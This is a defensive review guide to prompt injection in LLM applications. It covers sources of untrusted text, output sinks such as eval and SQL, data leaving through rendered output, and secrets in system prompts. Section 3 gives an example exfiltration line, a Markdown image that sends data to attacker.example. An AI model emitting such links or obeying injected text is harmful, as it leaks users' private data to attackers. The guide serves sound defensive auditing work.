# Prompt injection and model output

A model reads instructions and data as one stream of tokens, and there is no counterpart to a parameterised query. Assume that whoever writes any part of the prompt can choose the answer, and look at what the answer can do.

## 1. Who writes the text?

- **Direct**: the user of the application. Matters when the answer reaches something the user may not touch: another user's page, a tool with the server's rights, a shared cache or memory.
- **Indirect**: someone else, without the user noticing. Web pages, e-mails, tickets, uploaded files and their metadata, file and branch names, commit messages, product reviews, calendar entries, transcripts, text in images, database rows that a form filled.
- **Tool results**: whatever a tool returns is input again, also from your own API when it returns stored text of users.
- **Other models**: the answer of a sub-agent that read untrusted text is untrusted.

Signals: `f"...{document}..."` or a template literal in `messages`, `system`, `instructions`, `prompt`; `PromptTemplate`, `.format(`; a tool that returns `response.text`; a `role: "system"` or `"developer"` message with values in it, which gives the text of others the highest rank. Look for stored text in particular: one user writes it, another user's session reads it.

## 2. Where does the answer go?

| Sink | Signals | Sound control |
|---|---|---|
| Command, code | `subprocess`, `os.system`, `exec`, `eval`, `child_process`, `new Function`, `PythonREPLTool`, `vm.runInNewContext` | No interpreter: map the answer to a fixed set of actions. Otherwise a sandbox without network, secrets and shared files |
| SQL and other queries | `execute(completion...)`, text-to-SQL chains, `sql.raw(` | The code builds the query from parsed fields; or a database role that can only read the tables this user may see, with row-level security, a time limit and a row limit |
| URL that the server fetches | `requests.get(answer.url)`, `fetch(args.url)` | Allowlist of hosts, checked after redirects and on the resolved address |
| File path | `open(args["path"])`, `path.join(dir, name)` | Resolve, then check that the result is inside the folder |
| HTML, Markdown | `dangerouslySetInnerHTML`, `v-html`, `rehype-raw`, `marked(` without sanitiser, `Markup(`, `mark_safe` | Text output, or a sanitiser after the last change |
| Terminal, log, spreadsheet | `print(answer)` in a CLI, CSV export | Strip control sequences; neutralise a leading `=`, `+`, `-`, `@` |
| Decision | `if "APPROVED" in answer`, a score that opens an account | The decision comes from data the author of the text cannot change, or a person takes it |

`json.loads`, Zod, Pydantic and structured output check the form. A string field in a valid object still carries what the attacker wants, so follow each field to its sink.

## 3. Can data leave through the answer?

The prompt often holds more than the reader of the injected text may see. An answer carries it out without any tool:

- **Images and previews**: `![x](https://attacker.example/?q=<data>)` is fetched the moment it is rendered. `react-markdown` drops raw HTML but still renders images of any host. Look for a chat interface without a limit on image hosts, in the renderer or in `img-src` of the Content-Security-Policy, and for proxies that fetch any URL (`next/image` with `hostname: "**"`).
- **Links**: the user has to click; report it with that condition.
- **Tools that send**: mail, webhooks, web search and URL fetch all carry data in their arguments.

An application that combines private data, text of others and a way out has the complete path. Name all three with their lines; a fix takes away one of them.

## 4. What does the prompt hold?

Treat all of it as readable by the user. A key, a password or another customer's data in a system prompt is a finding of its own. So is an access rule that only stands there ("only answer questions about the user's own orders"). A system prompt that merely describes behaviour is no finding when it leaks.

## Typical false alarms

- The user's own text changes the user's own answer, and nothing else reads it.
- The answer is shown through a framework that escapes, such as `{answer}` in React.
- The answer is compared with an enum and an unknown value is refused; what each value does is harmless for every author of the text.
- A batch job over text that only the operator writes.

## Severity in one line

The attacker has the rights of the code at the sink, and it takes no luck: they can try again until the model complies.

Sources: OWASP GenAI LLM Top 10 2026, LLM01 Prompt Injection, LLM08 Hidden Context Exposure and LLM10 Improper Output Handling (August 2026); Anthropic, "Mitigate jailbreaks and prompt injections" (read December 2026); OpenAI, "Guardrails and human review" for agents (read December 2026).
